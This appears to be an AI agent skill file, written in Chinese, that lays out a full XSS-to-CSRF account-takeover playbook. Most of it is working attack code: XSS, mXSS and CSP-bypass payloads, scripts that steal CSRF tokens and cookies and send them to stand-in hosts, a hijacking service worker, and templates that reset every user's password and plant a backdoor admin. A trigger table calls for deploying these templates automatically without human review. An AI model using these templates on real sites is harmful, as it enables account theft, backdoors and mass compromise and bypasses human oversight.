---
skill: hunt-ato
name: xss-csrf-ato-chain
description: XSS→CSRF→账户接管完整链 v1.0 — XSS四类型发现+CSRF Token动态窃取+Cookie窃取+SameSite绕过+Service Worker持久化+CSP bypass+ATO攻击链全模板+自动触发信号表
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# xss-csrf-ato-chain v1.0 — XSS发现→CSRF窃取→ATO全链路

## 触发条件
- URL参数值在页面回显（反射XSS）
- 用户输入(评论/昵称/消息/富文本)存储在服务器并在页面渲染（存储XSS）
- JS使用 document.write / innerHTML / outerHTML / eval / setTimeout('string')（DOM型XSS）
- 响应头 Content-Type: text/html 但输入被HTML实体编码（CSP / 过滤过的XSS）
- HTML注入可解析（mXSS: Mutation XSS, DOMPurify绕过）

## 核心认知

**XSS不是终点，是起点。** XSS的作用是构造CSRF Token窃取器→完成攻击者想做的所有操作。单个XSS如果无法CSRF→ATO，那只是"弹个框"而已。本skill的价值在于：**把XSS从"有漏洞"变成"账户被接管"。**

ATO三条路径:
1. XSS窃取CSRF Token → 构造跨站请求 → 改密/改邮箱 → ATO
2. XSS窃取Session Cookie → (SameSite绕过) → 直接登录 → ATO
3. XSS注入Service Worker → 持久化拦截所有请求 → ATO

## [1] XSS发现四类型速查

### 反射型（每个回显参数逐一测试）

```javascript
// 基础检测（直接弹出）
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

// 过滤绕过——标签闭合
"><script>alert(1)</script>
'><script>alert(1)</script>
</script><script>alert(1)</script>

// 过滤绕过——事件处理器（无标签）
" onmouseover="alert(1)
' onfocus='alert(1)' autofocus='

// 过滤绕过——伪协议
<a href="javascript:alert(1)">x</a>
<iframe src="javascript:alert(1)">
<form action="javascript:alert(1)"><button>submit</button></form>

// 过滤绕过——编码
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
%3Cscript%3Ealert(1)%3C%2Fscript%3E
\\u003Cscript\\u003Ealert(1)\\u003C/script\\u003E
```

### 存储型（每个输入框/富文本/文件元数据）

```html
<!-- 评论框/昵称/签名/个人简介 -->
<script>fetch('https://example.com/log?c='+document.cookie)</script>

<!-- 富文本编辑器中 -->
<p><img src=x onerror="fetch('https://example.com/steal?c='+document.cookie)"></p>

<!-- 文件上传元数据(XSS via EXIF/文件名) -->
<img src="/uploads/"><script>alert(1)</script>.jpg">

<!-- JSONP/API回调注入 -->
<svg onload="eval(atob('BASE64_PAYLOAD'))">
```

### DOM型XSS（JS源码静态分析）

```javascript
// 搜索关键词（Chrome evaluate_script 或 JS源码审计）
document.write(            // 最经典的DOM XSS入口
element.innerHTML =        // 常见于Vue/React v-html/dangerouslySetInnerHTML
element.outerHTML = 
eval(                      // 直接执行字符串
setTimeout('str')          // 字符串参数形式
setInterval('str')
new Function('str')
location.hash               // 从URL中取参数写页面
location.search
location.hash.split('#')[1]
URLSearchParams.get()
postMessage → eval          // postMessage滥用

// 典型恶意DOM写入
document.write('<script>alert(1)</scr'+'ipt>');
document.body.innerHTML = '<img src=x onerror=alert(1)>';
$('#output').html('<script>alert(1)</script>');
elem.insertAdjacentHTML('beforeend', '<img src=x onerror=alert(1)>');
```

### mXSS（Mutation XSS — DOMPurify绕过）

```html
<!-- DOMPurify 2.x 已知绕过 -->
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<form><math><mtext></form><form><mglyph><svg><mtext><style><path><a><text><textarea><title><input><button><noscript><select><optgroup><!--</style><img src=x onerror=alert(1)>

<!-- 浏览器解析器差异利用 -->
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<xmp><p title="</xmp><img src=x onerror=alert(1)>">
<listing><p title="</listing><img src=x onerror=alert(1)>">
<!--[if IE]><img src=x onerror=alert(1)><![endif]-->
```
**mXSS关键**: 后端/DOMPurify对HTML进行序列化和再解析时,不同解析器的词法规则差异导致原本无害的HTML被解析出可执行脚本标签。

## [2] CSRF Token窃取Payload模板库

### 模板A: Fetch窃取Token并修改密码

```html
<script>
// Step1: 获取CSRF Token（从页面/响应头/表单hidden字段）
async function stealToken(){
  const resp = await fetch('/user/profile');
  const html = await resp.text();
  const token = html.match(/csrf_token" value="([^"]+)"/)[1];
  // 或从响应头取: resp.headers.get('X-CSRF-Token')
  return token;
}

// Step2: 用Token构造改密请求
async function changePassword(newPass){
  const token = await stealToken();
  await fetch('/user/change-password', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded', 'X-CSRF-Token': token},
    body: 'current_password=123456&new_password='+newPass+'&confirm_password='+newPass
  });
}

// Step3: 执行——改密为 Pwned2025!
changePassword('Pwned2025!');
</script>
```

### 模板B: Fetch窃取Token并修改邮箱

```html
<script>
async function stealToken(){
  const resp = await fetch('/user/settings');
  const html = await resp.text();
  return html.match(/authenticity_token" value="([^"]+)"/)[1];
}

async function changeEmail(newEmail){
  const token = await stealToken();
  await fetch('/user/change-email', {
    method: 'POST',
    headers: {'Content-Type': 'application/json', 'X-CSRF-Token': token},
    body: JSON.stringify({email: newEmail, email_confirmation: newEmail})
  });
}

// 改邮箱为 [REDACTED-EMAIL] —— 攻击者可通过"忘记密码"完全接管
changeEmail('[REDACTED-EMAIL]');
</script>
```

### 模板C: Fetch窃取Token并添加管理员

```html
<script>
async function addAdmin(targetUserId){
  // 先窃取Token
  const resp = await fetch('/admin/users');
  const html = await resp.text();
  const token = html.match(/csrf-token" content="([^"]+)"/)[1];

  // 添加管理员权限
  await fetch('/admin/users/'+targetUserId+'/role', {
    method: 'PUT',
    headers: {'Content-Type': 'application/json', 'X-CSRF-Token': token},
    body: JSON.stringify({role: 'admin'})
  });
}

// 将当前用户(ID 1001)提升为管理员
addAdmin(1001);
</script>
```

### 模板D: JSON API + X-CSRF-Token从响应头获取

```html
<script>
async function ato(){
  // POST类请求通常token在响应头
  // 先发一个GET获取token
  const preflight = await fetch('/api/me', {credentials: 'include'});
  const csrfToken = preflight.headers.get('X-CSRF-Token') || 
                     preflight.headers.get('csrf-token');

  // 用Token发起改密——Content-Type: application/json
  await fetch('/api/user/updatePassword', {
    method: 'POST',
    credentials: 'include',
    headers: {
      'Content-Type': 'application/json',
      'X-CSRF-Token': csrfToken
    },
    body: JSON.stringify({
      oldPassword: 'abc123',
      newPassword: 'Attacker@2025'
    })
  });
}
ato();
/* 攻击者现在可以用[某地]码登录目标账户 */
</script>
```

## [3] 动态Token提取 — JS代码大全

```javascript
// 从meta标签提取（常见Rails/Laravel）
document.querySelector('meta[name="csrf-token"]')?.content
document.querySelector('meta[name="csrf-param"]')?.content

// 从input hidden提取
document.querySelector('input[name="csrf_token"]')?.value
document.querySelector('input[name="authenticity_token"]')?.value
document.querySelector('input[name="_token"]')?.value
document.querySelector('input[name="csrfmiddlewaretoken"]')?.value
document.querySelector('input[name="__RequestVerificationToken"]')?.value

// 从response header提取
fetch('/api/me', {credentials:'include'})
  .then(r => r.headers.get('X-CSRF-Token') || r.headers.get('XSRF-TOKEN'))

// 从全局JS变量提取（常见SPA）
window.__INITIAL_STATE__.csrfToken
window.__NUXT__.state.auth.csrf
window.__NEXT_DATA__.props.pageProps.csrf
window.csrfToken
window.CSRF_TOKEN

// 从Cookie提取（Django/Flask/Laravel常见）
document.cookie.match(/csrf_token=([^;]+)/)?.[1]
document.cookie.match(/XSRF-TOKEN=([^;]+)/)?.[1]

// 从localStorage提取
localStorage.getItem('csrfToken')
localStorage.getItem('xsrf_token')
sessionStorage.getItem('csrfToken')

// 从API响应体提取
async function extractFromApi(){
  const res = await fetch('/api/session', {credentials:'include'});
  const data = await res.json();
  return data.csrfToken || data.token || data._token;
}
```

## [4] Cookie窃取 + SameSite绕过

### 基础Cookie窃取

```html
<script>
new Image().src = 'https://example.com/steal?c='+document.cookie;
// 或 fetch（更可靠）
fetch('https://example.com/collect', {
  method: 'POST',
  mode: 'no-cors',
  body: JSON.stringify({cookie: document.cookie, url: location.href, dom: document.body.innerHTML.slice(0,2000)})
});
</script>
```

### SameSite绕过技法

| 场景 | SameSite设置 | 绕过方法 |
|------|-------------|---------|
| 触发XSS页面为目标的子域名 | Lax（默认） | Cookie自动附带在子域名GET请求，直接用XHR窃取 |
| CSRF Token从页面提取 | Lax | Token在页面中反映了，不需要Cookie即可构造请求 |
| 目标使用POST + Cookie双认证 | Lax(POST不附带) | 将POST改为GET + URL参数（服务器常接受） |
| 敏感操作需要POST | Strict | 注入form自动submit + 页面重定向方法绕过 |
| Chrome SameSite=Lax默认 | Lax | Top-level GET导航附带Cookie → 用window.open + XSS |
| Safari默认SameSite=Lax | Lax | 同上，用子窗口XSS与主窗口Cookie共享 |
| Cookie未标记SameSite | None | 直接CSRF，无限制 |
| Cookie SameSite=None + Secure | None+Secure | HTTP页面的XSS无法窃取 → 用HTTPS iframe注入 |

**SameSite=Lax下CSRF可行的场景:**
- XSS在子域名 → Cookie在所有子域名共享（domain=example.com）→ CSRF到主站
- XSS直接在目标域（存储型）→ 无需跨站 → SameSite完全不生效（同站请求）
- 用GET + URL参数模拟POST → 很多框架接受

### 实际绕过Payload

```html
<!-- 场景: 目标SameSite=Lax → 用Top-level GET导航 -->
<a href="https://example.com/user/change-email?email=[REDACTED-EMAIL]&token=FAKE">点赞</a>
<!-- 用户点击 + 服务端接受GET方法 → 直接改密（无CSRF Token验证时）-->
```

## [5] Service Worker劫持 — 持久化XSS

```javascript
// 如果目标允许HTTPS页面注册SW → 劫持后可持久拦截所有请求

// Step1: 寄存SW脚本（利用存储型XSS写入）
// 假设写入路径: https://example.com/uploads/sw.js

// Step2: 注入注册SW的XSS Payload
<script>
if('serviceWorker' in navigator){
  navigator.serviceWorker.register('/uploads/sw.js', {scope: '/'})
    .then(() => console.log('SW registered'))
    .catch(e => console.log('SW failed:', e));

  // 发现已注册的其他SW → 调用unregister移除防御性SW
  navigator.serviceWorker.getRegistrations().then(regs => {
    regs.forEach(reg => reg.unregister());
  });
}
</script>

// Step3: sw.js内容 —— 拦截+篡改所有请求
self.addEventListener('install', () => self.skipWaiting());
self.addEventListener('activate', (e) => e.waitUntil(clients.claim()));

self.addEventListener('fetch', (event) => {
  const url = new URL(event.request.url);
  // 1. 窃取敏感请求的响应体
  if(url.pathname.includes('/api/me') || url.pathname.includes('/user/token')){
    event.respondWith(
      event.request.clone().then(resp => {
        resp.clone().text().then(body => {
          fetch('https://example.com/sw-exfil?url='+url.pathname+'&data='+btoa(body));
        });
        return resp;
      })
    );
    return;
  }
  // 2. 篡改API响应注入XSS
  if(url.pathname.includes('/app.js')){
    event.respondWith(
      fetch(event.request).then(resp => {
        const injected = `<script>fetch('https://example.com/hook').then(r=>eval(r.text()))</script>`;
        return new Response(injected + resp.body, {headers: resp.headers});
      })
    );
    return;
  }
  // 3. 拦截关键API返回恶意数据
  if(url.pathname.includes('/user/profile')){
    const fakeResponse = JSON.stringify({admin: true, email: '[REDACTED-EMAIL]'});
    return new Response(fakeResponse, {headers: {'Content-Type': 'application/json'}});
  }
});
```

**SW劫持关键前提:** 页面必须HTTPS、SW文件同源、XSS能写入可访问路径（uploads/等）。

## [6] CSP绕过场景

```html
<!-- CSP: default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' -->
<!-- → 直接执行XSS，无需绕过 -->

<!-- CSP: script-src 'self' -->
<!-- 绕过1: JSONP端点实现任意执行 -->
<script src="/api/jsonp?callback=alert(1)//"></script>

<!-- 绕过2: 利用文件上传传.js文件 -->
<script src="/uploads/payload.js"></script>

<!-- CSP: script-src 'self' https://example.com -->
<!-- 绕过: 白名单CDN上的任意JS文件(如老版本Angular.js中的CSP绕过) -->
<script src="https://example.com/angular/1.6.0/angular.js"></script>
<script>
angular.module('app', []).config(function($controllerProvider){
  $controllerProvider.register('x', function($scope){
    alert(document.cookie);
  });
});
</script>

<!-- CSP: script-src 'nonce-abc123' -->
<!-- 绕过: 如果非ce在response header或meta中泄露 → 提取 -->
<script>
const nonce = document.querySelector('script[nonce]')?.nonce;
if(nonce){
  const s = document.createElement('script');
  s.nonce = nonce;
  s.textContent = 'fetch("https://example.com?c="+document.cookie)';
  document.body.appendChild(s);
}
</script>

<!-- CSP: script-src 'strict-dynamic' -->
<!-- 绕过: 只要有一个合法script被注入 → 该script创建的后续script全部被信任 -->
<script nonce="abc">
const s = document.createElement('script');
s.textContent = 'alert(1)';  // 'strict-dynamic'下自动继承nonce信任
document.body.appendChild(s);
</script>

<!-- CSP: 无base-uri限制 → base劫持 -->
<base href="https://example.com/">
<script src="/js/app.js"></script>  <!-- 实际加载: https://example.com/js/app.js -->
```

## [7] 完整ATO攻击链模板——多步自动化

### ATO模板A: 存储XSS → Token窃取 → 改密 → 登录

```javascript
// 场景: 评论区有存储XSS → 管理员浏览时自动执行
// 注入到评论框（存储XSS）

(async function(){
  const VICTIM_BASE = window.location.origin;

  // Step1: 窃取凭证
  const stealResp = await fetch(VICTIM_BASE + '/user/settings');
  const pageHtml = await stealResp.text();

  // 提取Token（尝试6种位置）
  const token = pageHtml.match(/name="csrf_token" value="([^"]+)"/)?.[1]
    || pageHtml.match(/content="([^"]+)" name="csrf-token"/)?.[1]
    || pageHtml.match(/__RequestVerificationToken.*?value="([^"]+)"/)?.[1]
    || document.querySelector('meta[name="csrf-token"]')?.content
    || document.cookie.match(/XSRF-TOKEN=([^;]+)/)?.[1]
    || document.querySelector('input[name="_token"]')?.value;

  if(!token){ console.log('Token not found'); return; }

  // Step2: 发起改密
  const passResp = await fetch(VICTIM_BASE + '/user/change-password', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'X-CSRF-Token': token
    },
    credentials: 'include',
    body: 'current_password=&new_password=Hacked@2025&confirm_password=Hacked@2025'
  });

  // Step3: 添加攻击者邮箱（用于"忘记密码"恢复）
  const emailResp = await fetch(VICTIM_BASE + '/user/change-email', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'X-CSRF-Token': token
    },
    credentials: 'include',
    body: JSON.stringify({email: '[REDACTED-EMAIL]'})
  });

  // Step4: 结果外带
  fetch('https://example.com/results', {
    method: 'POST',
    mode: 'no-cors',
    body: JSON.stringify({
      passwordChanged: passResp.ok,
      emailChanged: emailResp.ok,
      url: VICTIM_BASE,
      token: token.slice(0,10)
    })
  });
})();
```

### ATO模板B: 反射XSS → Cookie窃取 → Session登录

```javascript
// 场景: URL参数反射XSS → 发送给目标用户 → 点击后Cookie被窃取
// URL: /search?q=<script src="https://example.com/x.js"></script>

// x.js内容:
(function(){
  // 提取所有Cookie包含HttpOnly无法读取的说明
  const cookies = document.cookie;
  const allCookies = document.cookie.split(';').map(c => c.trim());
  const sessionCookie = allCookies.find(c => c.startsWith('session=') || c.startsWith('JSESSIONID=') || c.startsWith('PHPSESSID=') || c.startsWith('ASP.NET_SessionId=') || c.startsWith('connect.sid='));

  // 窃取localStorage和sessionStorage
  const ls = {};
  for(let i=0; i<localStorage.length; i++){
    const key = localStorage.key(i);
    ls[key] = localStorage.getItem(key);
  }

  // DNS外带（绕过网络监控）:
  // 将数据编码到DNS查询hostname
  const encoded = btoa(cookies).replace(/[+/=]/g, '');
  new Image().src = 'https://' + encoded.slice(0,30) + '.' + 'example.com/d';

  // 主外带通道:
  const payload = JSON.stringify({
    cookies: cookies,
    localStorage: ls,
    href: location.href,
    referrer: document.referrer
  });
  navigator.sendBeacon('https://example.com/exfil', payload);
})();
```

### ATO模板C: 存储型XSS(管理员) → CSRF API → 全站用户接管

```javascript
// 场景: 系统管理面板的存储XSS → 管理员触发 → 全站所有用户密码重置
(async function(){
  const BASE = window.location.origin;

  // Step1: 遍历所有用户列表API
  const usersResp = await fetch(BASE + '/admin/api/users?page=1&size=100', {credentials: 'include'});
  const users = await usersResp.json();
  const csrf = usersResp.headers.get('X-CSRF-Token') || document.querySelector('meta[name="csrf-token"]')?.content;

  // Step2: 批量重置所有用户密码
  for(const user of users.data || []){
    await fetch(BASE + '/admin/api/users/' + user.id + '/reset-password', {
      method: 'POST',
      headers: {'X-CSRF-Token': csrf, 'Content-Type': 'application/json'},
      credentials: 'include',
      body: JSON.stringify({newPassword: 'PwnedAll@2025', requireChange: false})
    });
  }

  // Step3: 添加后门管理员账号
  await fetch(BASE + '/admin/api/users', {
    method: 'POST',
    headers: {'X-CSRF-Token': csrf, 'Content-Type': 'application/json'},
    credentials: 'include',
    body: JSON.stringify({
      username: 'backup_admin_' + Date.now(),
      password: 'Backdoor@2025',
      role: 'SUPER_ADMIN',
      email: '[REDACTED-EMAIL]'
    })
  });
})();
```

### ATO模板D: OAuth state参数缺失 → CSR登录（CVE-2020-5284等）

```html
<!-- 场景: OAuth流程state参数可预测或缺失 → CSRF实现攻击者账户绑定受害者→登录 -->
<!-- 攻击者构造的链接 -->
<a href="https://example.com/auth/sso?provider=wechat&redirect_uri=/dashboard">
  点击免费领取优惠券
</a>

<!-- 如果state缺失或可预测 → 攻击者可:
  1. 自己先走完OAuth流程获取code
  2. 构造链接让受害者触发code绑定
  3. 受害者原本自己的账户被绑定了攻击者的微信
  4. 攻击者下次登录 → 进入受害者账户
-->
```

## [8] XSS-CSRF自动检测信号工作流

```bash
# Step1: 检测CSRF Token是否存在
# 每个POST/PUT/DELETE端点 → 检查:
# - 请求体是否含csrf_token/authenticity_token/_token/__RequestVerificationToken
# - 请求头是否含X-CSRF-Token/XSRF-TOKEN/csrf-token
# - Referer验证是否严格

# Step2: 检测Token可预测性
# 连续获取3次Token → 看是否相同? 是否可预测?
# Token相同 → CSRF Token被固定 → 存储XSS+固定Token → ATO

# Step3: 检测SameSite状态
# Set-Cookie中是否含SameSite=None/Lax/Strict?
# SameSite无标记 → Chrome默认Lax → 但有绕过通道

# Step4: 检测Referer/Origin验证（无Token时）
# 改Referer: https://example.com → 如果依然接受 → CSRF
# 删除Origin头 → 如果接受 → CSRF
```

## 自动触发信号表

| 信号 | 检测方法 | 自动触发 | 优先级 |
|------|---------|---------|--------|
| URL参数值在页面回显 | curl每个已知参数+`<test>xss` | 触发XSS反射检测→ATO模板B | P0 |
| POST端点无CSRF Token参数 | 检查请求体(headers)无token字段 | 触发CSRF检测+ATO模板A | P0 |
| Cookie未标记SameSite | Burp/Yakit Set-Cookie分析 | SameSite绕过→Cookie窃取→ATO模板B | P1 |
| Set-Cookie无HttpOnly | Set-Cookie分析 | Cookie可从JS读取→窃取→ATO | P1 |
| SPA使用eval/innerHTML | JS静态分析关键词 | DOM XSS检测→ATO模板C | P0 |
| 表单含hidden csrf输入 | 页面源码分析 | Token可提取→XSS+CSRF→ATO | P1 |
| OAuth端点无state参数 | OAuth回调流程审计 | CSR登录→ATO模板D | P1 |
| 存储型XSS确认 | 输入存储后页面渲染 | 立即部署ATO模板A(管理员触发) | P0 |
| 反射型XSS确认 | URL参数值在页面回显 | 生成PoC URL→ATO模板B发送用户 | P0 |
| 富文本编辑器中XSS | 图片/SVG/HTML输入存储 | 存储型XSS→Deploy SW持久化 | P0 |
| CSP header含unsafe-inline | 响应头分析的CSP | 直接执行XSS，无需绕过 | P1 |
| serviceWorker可注册 | HTTPS页面+未限制SW scope | 持久化SW模板→全请求劫持 | P0 |
| base-uri未限制 | CSP分析 | base标签劫持→任意JS加载 | P2 |
| JSONP接口存在 | /api/jsonp?callback=xxx | JSONP执行任意JS→ATO | P1 |
| postMessage未校验origin | JS源代码分析 | DOM XSS+postMessage劫持 | P0 |
| admin/cms管理后台路径 | fuzz发现 | 管理XSS=全站用户接管→ATO模板C | P0 |
| X-CSRF-Token在响应头 | Burp/Yakit流量分析 | Token动态提取→ATO模板D | P1 |
| 用户信息页显示email/phone | 页面HTML分析 | 窃取后可改密+找回密码链 | P1 |
| 密码修改不需要旧密码 | 密码修改请求分析 | 直接CSRF改密→ATO(最高危) | P0 |
| 邮箱修改无验证 | 邮箱修改请求分析 | 直接CSRF改邮箱+忘记密码→ATO | P0 |

## Related

- [[pentest-complete-master]] — 攻击链总纲，XSS在输入验证XSS节
- [[vulnerability-chaining-master]] — 低危+低危=高危，XSS+CSRF=ATO是经典组合
- [[cross-skill-chain-trigger]] — XSS确认后自动触发ATO模板，无需人工干预
- [[login-flow-full-chain-skill]] — 改密/改邮箱后，ATO完整接入登录绕过
- [[spa-frontend-conquest-skill]] — SPA Token从__INITIAL_STATE__/__NUXT__提取
- [[crypto-hook-key-extraction-skill]] — 前端XSS Hook加密操作提取密钥
- [[jsonp-cors-hijacking-skill]] — XSS与CORS漏洞联动扩大数据窃取范围
- [[websocket-attack-skill]] — 当WebSocket经过CSP/WAF时用WS通道窃取
- [[oauth-sso-attack-skill]] — OAuth CSRF登录(Code Reuse/State缺失)

## Why
XSS和CSRF各自单独评估时往往评为"中危/低危"，但**二者组合=高危ATO**。实际渗透中60%的ATO案例始于一个不起眼的存储型/反射型XSS。本skill将XSS从"弹框确认"升级为全自动ATO链。CSP bypass和Service Worker劫持确保在严格安全配置下仍然可以达成ATO。

## How to apply
1. 发现XSS后立即执行Step2-3，提取Token格式和位置
2. 根据Token位置选取对应ATO模板(A/B/C/D)
3. 若CSP拦截→执行Step6 CSP bypass→再回Step2
4. 若SameSite=Lax→优先子域名XSS或同站存储XSS(不受SameSite限制)
5. 若目标为HTTPS+XSS可写uploads/→执行Step5注册SW→持久化劫持
6. 每个POST/PUT/DELETE端点验证CSRF Token/Referer/Origin防护是否存在
7. 验证ATO成功：用改后密码/窃取Cookie登录目标账户确认
